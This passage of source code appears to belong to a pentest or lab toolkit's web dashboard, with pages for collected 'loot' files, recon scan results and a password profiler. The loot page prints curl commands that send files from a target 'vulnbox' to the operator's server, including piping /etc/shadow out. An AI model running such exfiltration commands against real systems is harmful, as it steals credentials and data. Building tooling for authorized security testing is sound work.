        help_f = tool_dir / "help.md"
        if not help_f.exists():
            help_f = tool_dir / "help.txt"
        if not help_f.exists():
            continue
        text = help_f.read_text(encoding="utf-8", errors="replace")
        if q in text.lower() or q in tname.lower():
            ctx = _extract_search_context(text, q)
            results.append({"section": "tools", "name": display, "key": tname,
                            "href": f"/tools/{tname}/", "context": ctx})

    return results


def _extract_search_context(text: str, query_lower: str, max_len: int = 120) -> str:
    for line in text.splitlines():
        if query_lower in line.lower():
            s = line.strip()
            if s.startswith("#"):
                s = s.lstrip("# ")
            if len(s) > max_len:
                s = s[:max_len - 3] + "..."
            return s
    return ""


def _discover_loot() -> list[dict]:
    if not LOOT_ROOT.is_dir():
        return []
    items: list[dict] = []
    for f in sorted(LOOT_ROOT.iterdir(), key=lambda p: p.name, reverse=True):
        if not f.is_file() or f.name.startswith("."):
            continue
        size = f.stat().st_size
        if size > 1_048_576:
            label = f"{size / 1_048_576:.1f} MB"
        elif size > 1024:
            label = f"{size / 1024:.1f} KB"
        else:
            label = f"{size} B"
        is_text = False
        preview = ""
        try:
            raw = f.read_bytes()[:512]
            raw.decode("utf-8", errors="strict")
            is_text = True
            preview = raw.decode("utf-8", errors="replace")[:200]
        except (UnicodeDecodeError, OSError):
            pass
        items.append({"name": f.name, "size": label, "bytes": size,
                       "is_text": is_text, "preview": preview})
    return items


def _save_loot_file(data: bytes, filename: str, client_ip: str) -> str:
    import time as _time
    LOOT_ROOT.mkdir(parents=True, exist_ok=True)
    ts = _time.strftime("%Y-%m-%d_%H-%M-%S")
    safe_name = Path(filename).name.replace("..", "").replace("/", "").replace("\\", "")
    # Byte di controllo fuori dai nomi; 180 byte lasciano posto a IP e data.
    safe_name = re.sub(r"[\x00-\x1f\x7f]", "_", safe_name)
    safe_name = safe_name.encode("utf-8", "replace")[-180:].decode("utf-8", "ignore") or "upload"
    dest_name = f"{client_ip}_{ts}_{safe_name}"
    dest = LOOT_ROOT / dest_name
    counter = 1
    while True:
        try:
            with open(dest, "xb") as handle:  # esclusivo: due upload nello stesso secondo
                handle.write(data)
            return dest.name
        except FileExistsError:
            dest = LOOT_ROOT / f"{client_ip}_{ts}_{counter}_{safe_name}"
            counter += 1


def _page_loot() -> str:
    items = _discover_loot()

    if _server is not None:
        port = _server.server_address[1]
        base = f"http://{_lhost}:{port}"
    else:
        base = ""

    rows = ""
    for it in items:
        ename = html.escape(it["name"])
        preview_html = ""
        if it["is_text"] and it["preview"]:
            preview_html = f'<div style="color:var(--text2);font-size:11px;margin-top:4px;white-space:pre-wrap;max-height:60px;overflow:hidden">{html.escape(it["preview"])}</div>'
        uname = quote(it["name"], safe="")
        rows += f"""<div class="file-card">
<div style="min-width:0;flex:1"><div class="fname">{ename}</div>{preview_html}</div>
<div class="fsize" style="margin:0 12px">{it['size']}</div>
<div class="actions">
<a class="btn" href="/loot/view/{uname}">Apri</a>
<a class="btn" href="/loot/raw/{uname}">Scarica</a>
<button class="btn btn-danger" data-name="{ename}" onclick="deleteLoot(this.dataset.name)">Elimina</button>
</div>
</div>\n"""

    if not items:
        rows = '<p style="color:var(--text2)">Nessun file ricevuto. Usa <code>curl</code> dalla vulnbox per caricare file.</p>'

    curl_examples = ""
    if base:
        curl_examples = f"""<div style="margin:20px 0">
<h3 style="color:var(--text);margin-bottom:10px">Comandi dalla vulnbox</h3>
<div class="dc-cmd"><code>curl -F "file=@/path/file" {base}/upload</code></div>
<div style="color:var(--text2);font-size:12px;margin-bottom:8px">Upload file singolo</div>
<div class="dc-cmd"><code>cat /etc/shadow | curl -X POST -d @- {base}/upload/shadow.txt</code></div>
<div style="color:var(--text2);font-size:12px;margin-bottom:8px">Upload via pipe</div>
<div class="dc-cmd"><code>curl -T /tmp/db.sqlite {base}/upload/db.sqlite</code></div>
<div style="color:var(--text2);font-size:12px;margin-bottom:8px">Upload con PUT</div>
</div>"""

    body = f"""<div class="container">
<div class="breadcrumb"><a href="/">Home</a> <span>/</span> Loot</div>
<div class="page-title">Loot</div>
<div class="page-sub">{len(items)} file ricevuti dalla vulnbox</div>
{curl_examples}
<div class="btn-group">
<button class="btn btn-danger" onclick="if(confirm('Eliminare TUTTI i file loot?'))clearLoot()">Svuota loot</button>
</div>
{rows}
</div>
<script>
function deleteLoot(name){{
  if(!confirm('Eliminare '+name+'?'))return;
  fetch('/api/loot/delete',{{method:'POST',headers:{{'Content-Type':'application/json'}},
    body:JSON.stringify({{name:name}})}})
  .then(r=>r.json()).then(d=>{{if(d.ok)location.reload();else alert(d.error);}});
}}
function clearLoot(){{
  fetch('/api/loot/clear',{{method:'POST'}})
  .then(r=>r.json()).then(d=>{{if(d.ok)location.reload();else alert(d.error);}});
}}
</script>"""
    return _base_html("Loot", body, active="loot")


def _page_loot_view(name: str) -> str:
    fpath = LOOT_ROOT / name
    is_binary = False
    content = ""
    if fpath.is_file():
        try:
            content = fpath.read_text(encoding="utf-8", errors="strict")
        except (UnicodeDecodeError, ValueError):
            is_binary = True

    ename = html.escape(name)

    if is_binary:
        size = fpath.stat().st_size
        if size > 1_048_576:
            label = f"{size / 1_048_576:.1f} MB"
        elif size > 1024:
            label = f"{size / 1024:.1f} KB"
        else:
            label = f"{size} B"
        viewer = f"""<div style="text-align:center;padding:40px 0;color:var(--text2)">
<p>File binario — {label}</p>
<a href="/loot/raw/{quote(name, safe='')}" class="btn btn-primary" style="margin-top:12px">Scarica</a>
</div>"""
    else:
        viewer = f'<pre style="background:var(--code-bg);border:1px solid var(--border);border-radius:6px;padding:14px;overflow-x:auto;font-size:12.5px;line-height:1.6;color:var(--text);white-space:pre-wrap;word-break:break-all">{html.escape(content)}</pre>'

    body = f"""<div class="container">
<div class="breadcrumb"><a href="/">Home</a> <span>/</span> <a href="/loot/">Loot</a> <span>/</span> {ename}</div>
<div class="page-title" style="word-break:break-all">{ename}</div>
{viewer}
</div>"""
    return _base_html(f"Loot — {name}", body, active="loot")


# ---------------------------------------------------------------------------
# Recon — archivio delle scansioni (recon/<id>/) e pagina live
# ---------------------------------------------------------------------------
# lib.recon importa questo modulo: l'import resta dentro le funzioni.

def _count_recon_scans() -> int:
    from lib.recon import RECON_ROOT
    return len(list(RECON_ROOT.glob("[0-9]*/meta.json"))) if RECON_ROOT.is_dir() else 0


def _format_duration(start: str | None, end: str | None) -> str:
    from datetime import datetime
    try:
        begin = datetime.fromisoformat(start or "")
        stop = datetime.fromisoformat(end) if end else datetime.now().astimezone()
    except ValueError:
        return "—"
    total = max(int((stop - begin).total_seconds()), 0)
    hours, rest = divmod(total, 3600)
    return f"{hours}:{rest // 60:02d}:{rest % 60:02d}" if hours else f"{rest // 60}:{rest % 60:02d}"


_CSS_RECON = """<style>
.rc-wrap [hidden]{display:none!important}
.rc-wrap{max-width:1280px;margin:0 auto;padding:24px 24px 80px}
.rc-search{display:flex;gap:8px;margin-bottom:16px}
.rc-search input,.rc-filters input,.rc-filters select{background:var(--bg);border:1px solid var(--border);
border-radius:4px;padding:7px 12px;color:var(--text);font-family:inherit;font-size:13px;outline:none}
.rc-search input{flex:1;max-width:460px}
.rc-search input:focus,.rc-filters input:focus,.rc-filters select:focus{border-color:var(--accent)}
.rc-scroll{overflow-x:auto;border:1px solid var(--border);border-radius:6px}
.rc-scroll .log-table td{word-break:normal}
.rc-st{display:inline-block;padding:1px 8px;border-radius:3px;font-size:11px;font-weight:600;
border:1px solid var(--border);color:var(--text2);white-space:nowrap}
.rc-st.running{color:var(--yellow);border-color:var(--yellow)}
.rc-st.done,.rc-st.open,.rc-st.up{color:var(--green);border-color:var(--green)}
.rc-st.error,.rc-st.empty-root{color:var(--red);border-color:var(--red)}
.rc-head{position:sticky;top:var(--rc-top,48px);z-index:5;background:var(--bg);
border-bottom:1px solid var(--border);padding:12px 0;margin-bottom:12px}
.rc-title{display:flex;align-items:baseline;gap:12px;flex-wrap:wrap;margin-bottom:10px}
.rc-title b{font-size:20px;color:var(--accent)}
.rc-title .dim{color:var(--text2);font-size:12px}
.rc-badges{display:flex;flex-wrap:wrap;gap:5px;margin-bottom:10px}
.rc-badge{font-family:inherit;font-size:11px;padding:3px 8px;border-radius:4px;cursor:pointer;
background:var(--surface);border:1px solid var(--border);color:var(--text2)}
.rc-badge:hover,.rc-badge:focus-visible{border-color:var(--accent);outline:none}
.rc-badge.running{color:var(--yellow)}.rc-badge.done{color:var(--green)}
.rc-badge.error{color:var(--red)}.rc-badge.skipped{opacity:.5}
.rc-badge.sel{background:var(--accent);border-color:var(--accent);color:var(--bg);opacity:1;font-weight:700}
.rc-filters{display:flex;flex-wrap:wrap;gap:8px;align-items:center}
.rc-filters input{flex:1;min-width:180px}
.rc-ports{display:flex;flex-wrap:wrap;gap:5px;margin-top:8px}
.rc-ev{display:grid;grid-template-columns:70px 120px 110px 1fr;gap:10px;padding:7px 10px;
border-bottom:1px solid var(--border);font-size:13px;align-items:start}
.rc-ev:hover{background:var(--hover)}
.rc-ev .dim{color:var(--text2);font-size:12px}
.rc-ev .ttl{overflow-wrap:anywhere}
.rc-ev.warning .ttl{color:var(--yellow)}.rc-ev.hot .ttl{color:var(--red);font-weight:600}
.rc-ev summary{cursor:pointer;color:var(--text2);font-size:12px;margin-top:3px}
.rc-kv{display:grid;grid-template-columns:max-content 1fr;gap:2px 12px;font-size:12px;margin-top:4px}
.rc-kv span:nth-child(odd){color:var(--text2)}
.rc-kv span:nth-child(even){overflow-wrap:anywhere}
.rc-ev pre{background:var(--code-bg);border:1px solid var(--border);border-radius:4px;padding:8px 10px;
margin-top:6px;font-size:12px;white-space:pre-wrap;overflow-wrap:anywhere;max-height:420px;overflow-y:auto}
.rc-tabs{display:flex;gap:6px;margin:8px 0}
.rc-del{padding:3px 10px;font-size:11px}.rc-tabs .rc-del{margin-left:auto}
.rc-card{border:1px solid var(--border);border-left:4px solid var(--border);border-radius:6px;
background:var(--surface);margin:12px 0;padding:14px 16px}
.rc-card.warn{border-left-color:var(--yellow)}.rc-card.high{border-left-color:var(--red)}
.rc-card h2{display:flex;flex-wrap:wrap;gap:4px 12px;align-items:baseline;margin:0;font-size:15px;border:0;padding:0}
.rc-card h2 b{font-size:20px;color:var(--accent)}
.rc-card h2 .sw{color:var(--text2);font-weight:400;overflow-wrap:anywhere}
.rc-card p{margin:8px 0 10px;line-height:1.55;font-size:14px;max-width:85ch;overflow-wrap:anywhere}
.rc-found{display:grid;grid-template-columns:minmax(130px,max-content) 1fr;gap:6px 16px;font-size:13px;
border-top:1px solid var(--border);padding-top:10px;margin:0}
.rc-found dt{color:var(--text2)}.rc-found dt.warn{color:var(--yellow)}.rc-found dt.high{color:var(--red);font-weight:600}
.rc-found dd{margin:0;min-width:0;overflow-wrap:anywhere}
.rc-found summary{cursor:pointer;color:var(--text2)}
.rc-next{margin:10px 0 0;padding-left:18px;font-size:13px}.rc-next li{margin:2px 0}
.rc-foot{margin-top:10px;display:flex;flex-wrap:wrap;gap:6px 14px;align-items:center;font-size:12px;color:var(--text2)}
.rc-foot button{background:none;border:0;padding:0;color:var(--accent);cursor:pointer;font:inherit}
@media(max-width:600px){.rc-found{grid-template-columns:1fr;gap:2px}.rc-found dd{margin-bottom:8px}}
.rc-empty{padding:28px;text-align:center;color:var(--text2);font-size:13px}
@media(max-width:768px){.rc-wrap{padding:12px 12px 60px}.rc-head{position:static}
.rc-ev{grid-template-columns:auto auto 1fr}.rc-ev .ttl{grid-column:1/-1}}
</style>"""


# Usato dall'elenco e dalla pagina della scansione.
_JS_RECON_DELETE = """<script>
document.querySelectorAll('.rc-del').forEach(function(b){
  b.addEventListener('click',function(){
    if(!confirm('Eliminare la scansione #'+b.dataset.id+' ('+b.dataset.target+')?\\nReport, output e mirror vengono cancellati per sempre.'))return;
    b.disabled=true;
    fetch('/api/recon/delete',{method:'POST',headers:{'Content-Type':'application/json'},
      body:JSON.stringify({id:b.dataset.id})})
    .then(function(r){return r.json();}).then(function(d){
      if(!d.ok)throw new Error(d.error);
      if(b.dataset.next)location.href=b.dataset.next;else location.reload();
    }).catch(function(e){b.disabled=false;alert(e.message);});
  });
});
</script>"""


def _recon_delete_button(scan_id: str, target: str, next_url: str = "") -> str:
    return (f'<button class="btn btn-danger rc-del" type="button" data-id="{html.escape(scan_id)}" '
            f'data-target="{html.escape(target)}" data-next="{html.escape(next_url)}" '
            f'aria-label="Elimina la scansione #{html.escape(scan_id)}">Elimina</button>')


def _page_recon_list(query: str) -> str:
    from lib.recon import list_scans
    scans = list_scans(query)
    rows = ""
    for scan in scans:
        steps = (scan.get("steps") or {}).values()
        closed = sum(s.get("status") in ("done", "skipped", "error") for s in steps)
        status = html.escape(str(scan.get("status")))
        ports = scan["open_ports"]
        shown = ", ".join(str(p) if proto == "tcp" else f"{p}/{proto}" for p, proto in ports[:12])
        shown += f" (+{len(ports) - 12})" if len(ports) > 12 else ""
        name = f' <span class="log-ts">{html.escape(str(scan["name"]))}</span>' if scan.get("name") else ""
        scan_id = html.escape(str(scan["id"]))
        rows += (
            f'<tr><td><a href="/recon/{scan_id}">#{scan_id}</a></td>'
            f'<td><a href="/recon/{scan_id}">{html.escape(str(scan.get("target")))}</a>{name}</td>'
            f'<td>{html.escape(str(scan.get("mode")))}</td>'
            f'<td><span class="rc-st {status}">{status}</span></td>'
            f'<td>{closed}/{len(steps)}</td>'
            f'<td>{len(ports)}<span class="log-ts"> {html.escape(shown)}</span></td>'
            f'<td>{scan["warnings"]}</td>'
            f'<td>{_format_duration(scan.get("started_at"), scan.get("finished_at"))}</td>'
            f'<td>{_recon_delete_button(str(scan["id"]), str(scan.get("target")))}</td></tr>')
    if rows:
        table = f"""<div class="rc-scroll"><table class="log-table"><thead><tr>
<th>#ID</th><th>Target</th><th>Mode</th><th>Stato</th><th>Step</th><th>Porte aperte</th><th>Warning</th><th>Durata</th><th></th>
</tr></thead><tbody>{rows}</tbody></table></div>"""
    elif query:
        table = f'<p class="rc-empty">Nessuna scansione per “{html.escape(query)}”.</p>'
    else:
        table = '<p class="rc-empty">Nessuna scansione. Avviane una da slconsole con <code>recon &lt;target&gt;</code>.</p>'
    running = any(s.get("status") == "running" for s in scans)
    refresh = """<script>
setInterval(function(){
  var i=document.getElementById('rc-q');
  if(document.activeElement!==i&&i.value===i.defaultValue)location.reload();
},5000);
</script>""" if running else ""
    body = f"""{_CSS_RECON}<div class="rc-wrap">
<div class="breadcrumb"><a href="/">Home</a> <span>/</span> Recon</div>
<div class="page-title">Recon</div>
<form class="rc-search" action="/recon" method="get">
<input type="text" id="rc-q" name="q" value="{html.escape(query)}" placeholder="Numero scansione (1, #12, 0012) o target" aria-label="Cerca scansione" autocomplete="off" spellcheck="false">
<button class="btn btn-primary" type="submit">Cerca</button>
</form>
{table}
</div>{_JS_RECON_DELETE}{refresh}"""
    return _base_html("Recon", body, active="recon")


# Ogni valore che arriva dal target passa da textContent: niente innerHTML.
_JS_RECON = r"""
(function(){
'use strict';
var ID=document.getElementById('rc-root').dataset.id, API='/api/recon/'+ID;
var POLL=1500, PAGE=500;
var STATES=['open','filtered','open|filtered','diff','smb-signing','share-entry','file-preview','error'];
var $=function(id){return document.getElementById(id);};
var events=[], meta=null, last=0, skew=0, limit=PAGE;
var ports=new Map(), states=new Set(STATES), counts={};
var KEYS=['type','port','state','q'], filter={}, view='ports', summary=null;

function el(tag,cls,text){
  var n=document.createElement(tag);
  if(cls)n.className=cls;
  if(text!==undefined&&text!==null)n.textContent=String(text);
  return n;
}
function readUrl(){
  var p=new URLSearchParams(location.search);
  KEYS.forEach(function(k){filter[k]=p.get(k)||'';});
  if(filter.type==='warnings')filter.type='warning';
  view=p.get('view')==='log'||KEYS.some(function(k){return filter[k];})?'log':'ports';
}
function showView(){
  $('rc-log').hidden=view!=='log'; $('rc-cards').hidden=view!=='ports';
  [['rc-tab-ports','ports'],['rc-tab-log','log']].forEach(function(t){
    $(t[0]).classList.toggle('sel',view===t[1]);
    $(t[0]).setAttribute('aria-pressed',view===t[1]?'true':'false');
  });
}
function setView(v){
  view=v;
  if(v==='ports')KEYS.forEach(function(k){filter[k]='';});
  setFilter('q',filter.q); showView();
}
function items(f){
  var dd=el('dd'), list=f.items, first=list.slice(0,6), rest=list.slice(6);
  first.forEach(function(t){dd.appendChild(el('div',null,t));});
  if(rest.length||f.more){
    var d=el('details'); d.dataset.key=f.label;
    d.appendChild(el('summary',null,'altri '+(rest.length+(f.more||0))));
    rest.forEach(function(t){d.appendChild(el('div',null,t));});
    if(f.more)d.appendChild(el('div',null,'… '+f.more+' non mostrati: vedi il registro eventi'));
    dd.appendChild(d);
  }
  return dd;
}
function card(p){
  var c=el('section','rc-card '+p.level), h=el('h2'); c.dataset.port=p.port+'/'+p.proto;
  h.appendChild(el('b',null,p.port+'/'+p.proto)); h.appendChild(el('span',null,p.service));
  if(p.software)h.appendChild(el('span','sw',p.software+(p.extra?' ('+p.extra+')':'')));
  c.appendChild(h); c.appendChild(el('p',null,p.caption));
  if(p.findings.length){
    var dl=el('dl','rc-found');
    p.findings.forEach(function(f){dl.appendChild(el('dt',f.level,f.label)); dl.appendChild(items(f));});
    c.appendChild(dl);
  }
  if(p.next.length){
    var ul=el('ul','rc-next'); p.next.forEach(function(t){ul.appendChild(el('li',null,t));});
    c.appendChild(ul);
  }
  var foot=el('div','rc-foot'), log=el('button',null,'Eventi di questa porta'); log.type='button';
  log.addEventListener('click',function(){view='log';setFilter('port',String(p.port));showView();window.scrollTo(0,0);});
  foot.appendChild(log);
  if(p.failed_checks)foot.appendChild(el('span',null,(p.failed_checks===1?'1 controllo non riuscito':p.failed_checks+' controlli non riusciti')+': dati forse incompleti'));
  c.appendChild(foot);
  return c;
}
function renderCards(){
  var box=$('rc-cards'), key=JSON.stringify([summary,meta.status]);
  if(box._key===key)return; box._key=key;
  // Le voci aperte restano aperte quando arrivano nuovi risultati.
  var open=new Set(Array.from(box.querySelectorAll('details[open]')).map(function(d){
    return d.closest('.rc-card').dataset.port+d.dataset.key;}));
  var list=(summary&&summary.ports)||[], nodes=[];
  ((summary&&summary.host)||[]).forEach(function(h){nodes.push(el('div','dim',h.label+': '+h.text));});
  nodes=nodes.concat(list.map(card));
  if(!list.length)nodes.push(el('p','rc-empty',meta.status==='running'?'Ricerca delle porte in corso…':'Nessuna porta aperta trovata.'));
  box.replaceChildren.apply(box,nodes);
  box.querySelectorAll('details').forEach(function(d){
    if(open.has(d.closest('.rc-card').dataset.port+d.dataset.key))d.open=true;});
}
function setFilter(key,value){
  filter[key]=value;
  var p=new URLSearchParams();
  KEYS.forEach(function(k){if(filter[k])p.set(k,filter[k]);});
  if(view==='log'&&!p.toString())p.set('view','log');
  var qs=p.toString();
  history.replaceState(null,'',location.pathname+(qs?'?'+qs:''));
  limit=PAGE; renderHead(); renderEvents();
}
function text(e){
  if(!e._text){
    var parts=[e.title,e.state,e.port], d=e.details||{};
    Object.keys(d).forEach(function(k){parts.push(d[k]);});
    e._text=parts.filter(function(v){return v!==null&&v!==undefined;}).join('\n').toLowerCase();
  }
  return e._text;
}
function matches(e){
  if(filter.type&&filter.type.split(',').indexOf(e.scan_type)<0)return false;
  if(filter.port&&filter.port.split(',').indexOf(String(e.port))<0)return false;
  if(filter.state==='diff'){if(!e.details||!e.details.diff_only_in)return false;}
  else if(filter.state&&e.state!==filter.state)return false;
  return !filter.q||text(e).indexOf(filter.q.toLowerCase())>=0;
}
function rawLink(path){
  var name=String(path).split('/').pop(), a=el('a',null,name);
  a.href='/recon/'+ID+'/raw/'+encodeURIComponent(name);
  a.target='_blank'; a.rel='noopener';
  return a;
}
function details(e){
  var d=e.details||{}, blocks=[], grid=el('div','rc-kv');
  Object.keys(d).forEach(function(k){
    var v=d[k];
    if(v===''||v===null||v===undefined||v===false)return;
    if(k==='output'||k==='preview'||k==='stderr'){blocks.push(el('pre',null,v));return;}
    if(k==='truncated'){v='sì (contenuto completo nel file grezzo o sul target)';}
    grid.appendChild(el('span',null,k));
    var cell=el('span');
    if(k==='raw_file')cell.appendChild(rawLink(v)); else cell.textContent=String(v);
    grid.appendChild(cell);
  });
  if(!grid.childNodes.length&&!blocks.length)return null;
  var box=el('details');
  box.open=e.state==='empty-root'||e.state==='file-preview'||e.scan_type==='warning';
  box.appendChild(el('summary',null,'dettagli'));
  if(grid.childNodes.length)box.appendChild(grid);
  blocks.forEach(function(b){box.appendChild(b);});
  return box;
}
function row(e){
  var hot=e.state==='empty-root'||(e.details&&e.details.severity==='high');
  var r=el('div','rc-ev'+(e.scan_type==='warning'?' warning':'')+(hot?' hot':''));
  r.appendChild(el('span','dim',(e.ts||'').slice(11,19)));
  r.appendChild(el('span','dim',e.scan_type));
  var st=el('span'), chip=el('span','rc-st',e.state);
  if(/^[a-z-]+$/.test(e.state))chip.classList.add(e.state);
  st.appendChild(chip); r.appendChild(st);
  var t=el('div','ttl',e.title);
  if(e.details&&e.details.diff_only_in){
    t.appendChild(document.createTextNode(' '));
    t.appendChild(el('span','rc-st running','solo in '+e.details.diff_only_in));
  }
  var box=details(e); if(box)t.appendChild(box);
  r.appendChild(t);
  return r;
}
var shown=0, total=0;
function renderEvents(){
  shown=total=0; $('rc-events').replaceChildren(); addRows(events);
}
function addRows(list){
  var frag=document.createDocumentFragment();
  list.forEach(function(e){
    if(!matches(e))return;
    total++;
    if(shown<limit){frag.appendChild(row(e));shown++;}
  });
  $('rc-events').appendChild(frag);
  $('rc-count').textContent=total+' di '+events.length+' eventi';
  $('rc-empty').hidden=total>0;
  $('rc-empty').textContent=events.length?'Nessun evento con questi filtri.':'In attesa dei primi risultati…';
  $('rc-more').hidden=total<=shown;
  $('rc-more').textContent='Mostra altri '+Math.min(PAGE,total-shown);
}
function button(cls,label,selected,onclick,title){
  var b=el('button',cls+(selected?' sel':''),label);
  b.type='button'; b.setAttribute('aria-pressed',selected?'true':'false');
  if(title)b.title=title;
  b.addEventListener('click',onclick);
  return b;
}
function toggle(key,value){return function(){setFilter(key,filter[key]===value?'':value);};}
// Ridisegna un gruppo di pulsanti solo se è cambiato, senza perdere il focus.
function redraw(box,key,build){
  if(box._key===key)return;
  var idx=Array.prototype.indexOf.call(box.children,document.activeElement);
  box._key=key; box.replaceChildren.apply(box,build());
  if(idx>=0&&box.children[idx])box.children[idx].focus();
}
function renderHead(){
  if(!meta)return;
  $('rc-target').textContent=meta.target;
  $('rc-ip').textContent=(meta.ip&&meta.ip!==meta.target?meta.ip+' · ':'')+meta.mode+(meta.name?' · '+meta.name:'');
  $('rc-status').textContent=meta.status; $('rc-status').className='rc-st '+meta.status;
  $('rc-step').textContent=meta.current_step?'→ '+meta.current_step:'';
  var steps=meta.steps||{}, warn=counts.warning||0;
  var badges=Object.keys(steps).map(function(n){return [n,steps[n].status,counts[n]||0,steps[n].duration_s];});
  badges.push(['warning',warn?'error':'done',warn,null]);
  redraw($('rc-badges'),JSON.stringify([badges,filter.type]),function(){
    return badges.map(function(b){
      return button('rc-badge '+b[1],b[0]+(b[2]?' '+b[2]:''),filter.type===b[0],toggle('type',b[0]),
        b[0]==='warning'?warn+' warning':b[1]+(b[3]?' · '+b[3]+' s':''));
    });
  });
  var list=Array.from(ports.keys()).sort(function(a,b){return a-b;});
  redraw($('rc-ports'),JSON.stringify([list,filter.port]),function(){
    return list.map(function(p){
      return button('rc-badge',ports.get(p),filter.port===String(p),toggle('port',String(p)));
    });
  });
  fillSelect($('rc-type'),Object.keys(steps).concat('warning'),filter.type,'Tutti i tipi');
  fillSelect($('rc-state'),Array.from(states),filter.state,'Tutti gli stati');
  if(document.activeElement!==$('rc-q'))$('rc-q').value=filter.q;
}
function fillSelect(sel,values,value,label){
  if(value&&values.indexOf(value)<0)values=values.concat(value);
  var key=values.join('\n');
  if(sel._key!==key){
    sel._key=key;
    var first=el('option',null,label); first.value='';
    sel.replaceChildren.apply(sel,[first].concat(values.map(function(v){
      var o=el('option',null,v); o.value=v; return o;})));
  }
  sel.value=value;
}
function tick(){
  if(!meta)return;
  var end=meta.finished_at?Date.parse(meta.finished_at):Date.now()+skew;
  var s=Math.max(0,Math.floor((end-Date.parse(meta.started_at))/1000)), h=Math.floor(s/3600);
  var pad=function(n){return String(n).padStart(2,'0');};
  $('rc-time').textContent=(h?h+':'+pad(Math.floor(s%3600/60)):Math.floor(s/60))+':'+pad(s%60);
}
function poll(){
  fetch(API+'?summary=1&after='+last,{cache:'no-store'}).then(function(r){
    if(!r.ok)throw new Error('HTTP '+r.status);
    var date=Date.parse(r.headers.get('Date')); if(date)skew=date-Date.now();
    return r.json();
  }).then(function(d){
    var progressed=d.last_seq>last;
    last=d.last_seq; meta=d.meta; $('rc-offline').hidden=true;
    d.events.forEach(function(e){
      counts[e.scan_type]=(counts[e.scan_type]||0)+1;
      if(e.state)states.add(e.state);
      if(e.port&&(!ports.has(e.port)||e.proto==='tcp'))
        ports.set(e.port,e.proto&&e.proto!=='tcp'?e.port+'/'+e.proto:String(e.port));
    });
    events=events.concat(d.events);
    if(d.summary)summary=d.summary;
    renderCards();
    renderHead(); tick(); addRows(d.events);
    // La risposta è limitata: finché arrivano eventi si continua subito.
    if(progressed&&d.events.length)setTimeout(poll,meta.status==='running'?POLL:0);
    else if(meta.status==='running')setTimeout(poll,POLL);
    else clearInterval(clock);
  }).catch(function(){
    $('rc-offline').hidden=false; setTimeout(poll,POLL*3);
  });
}
$('rc-type').addEventListener('change',function(){setFilter('type',this.value);});
$('rc-state').addEventListener('change',function(){setFilter('state',this.value);});
var typing=null;
$('rc-q').addEventListener('input',function(){
  var v=this.value; clearTimeout(typing); typing=setTimeout(function(){setFilter('q',v.trim());},200);
});
$('rc-reset').addEventListener('click',function(){
  KEYS.forEach(function(k){filter[k]='';}); $('rc-q').value=''; setFilter('q','');
});
$('rc-more').addEventListener('click',function(){limit+=PAGE;renderEvents();});
$('rc-tab-ports').addEventListener('click',function(){setView('ports');});
$('rc-tab-log').addEventListener('click',function(){setView('log');});
window.addEventListener('popstate',function(){readUrl();showView();renderHead();renderEvents();});
function offset(){
  var bar=document.querySelector('.topbar');
  if(bar)document.documentElement.style.setProperty('--rc-top',bar.offsetHeight+'px');
}
window.addEventListener('resize',offset); offset();
readUrl(); showView();
var clock=setInterval(tick,1000);
poll();
})();
"""


def _page_recon_scan(scan_id: str, target: str) -> str:
    body = f"""{_CSS_RECON}<div class="rc-wrap" id="rc-root" data-id="{scan_id}">
<div class="breadcrumb"><a href="/">Home</a> <span>/</span> <a href="/recon">Recon</a> <span>/</span> #{scan_id}</div>
<div class="rc-head">
<div class="rc-title"><b>#{scan_id}</b> <span id="rc-target"></span> <span class="dim" id="rc-ip"></span>
<span class="rc-st" id="rc-status">…</span> <span id="rc-time"></span> <span class="dim" id="rc-step"></span>
<span class="rc-st error" id="rc-offline" hidden>SLWeb non raggiungibile, riprovo</span></div>
<div class="rc-tabs"><button class="rc-badge" type="button" id="rc-tab-ports">Porte e servizi</button>
<button class="rc-badge" type="button" id="rc-tab-log">Registro eventi</button>
{_recon_delete_button(scan_id, target, "/recon")}</div>
</div>
<div id="rc-cards"></div>
<div id="rc-log" hidden>
<div class="rc-badges" id="rc-badges"></div>
<div class="rc-filters">
<select id="rc-type" aria-label="Tipo di scan"></select>
<select id="rc-state" aria-label="Stato"></select>
<input type="text" id="rc-q" placeholder="Cerca in titoli, banner, output NSE, share, file…" aria-label="Cerca negli eventi" autocomplete="off" spellcheck="false">
<button class="btn" type="button" id="rc-reset">Azzera filtri</button>
<span class="log-ts" id="rc-count"></span>
</div>
<div class="rc-ports" id="rc-ports"></div>
<div id="rc-events"></div>
<p class="rc-empty" id="rc-empty">Caricamento…</p>
<button class="btn" type="button" id="rc-more" hidden></button>
</div>
</div>
<script>{_JS_RECON}</script>{_JS_RECON_DELETE}"""
    return _base_html(f"Recon #{scan_id}", body, active="recon")


def _page_burp() -> str:
    body = """\
<div class="container">
<div class="breadcrumb"><a href="/">Home</a> <span>/</span> BURP</div>
<div class="page-title">BURP</div>
<div class="page-sub">Better User Research Password — Profiler password avanzato</div>

<style>
.burp-section{border-bottom:1px solid var(--border);padding:16px 0}
.burp-section:last-of-type{border-bottom:none}
.burp-section-title{font-size:14px;font-weight:700;color:var(--accent);margin-bottom:10px}
.burp-field{display:flex;gap:8px;margin-bottom:8px;align-items:center}
.burp-field label{width:140px;flex-shrink:0;color:var(--text2);font-size:13px}
.burp-field input[type="text"],.burp-field input[type="number"]{flex:1;background:var(--surface);color:var(--text);border:1px solid var(--border);border-radius:4px;padding:7px 10px;font-family:inherit;font-size:13px;outline:none}
.burp-field input:focus{border-color:var(--accent)}
.burp-family-block{border:1px solid var(--border);border-radius:6px;padding:12px;margin:8px 0}
.burp-add-btn{background:none;border:1px dashed var(--border);color:var(--accent);padding:6px 16px;border-radius:4px;cursor:pointer;font-size:12px;font-family:inherit}
.burp-add-btn:hover{border-color:var(--accent)}
.burp-remove-btn{background:none;border:none;color:#e55;cursor:pointer;font-size:18px;padding:0 8px;line-height:1}
.burp-level-row{display:flex;gap:6px;margin:12px 0}
.burp-level-btn{padding:7px 18px;border-radius:4px;font-size:13px;font-weight:600;cursor:pointer;border:1px solid var(--border);background:var(--surface);color:var(--text2);transition:all .15s;font-family:inherit}
.burp-level-btn:hover{border-color:var(--accent);color:var(--text)}
.burp-level-btn.active{background:var(--accent);color:#fff;border-color:var(--accent)}
.burp-generate-btn{background:var(--green,#4c9);color:#fff;border:none;padding:10px 30px;border-radius:4px;font-size:14px;font-weight:600;cursor:pointer;font-family:inherit}
.burp-generate-btn:hover{opacity:.9}
.burp-generate-btn:disabled{opacity:.5;cursor:not-allowed}
.burp-result{margin-top:16px;border:1px solid var(--border);border-radius:6px;padding:16px}
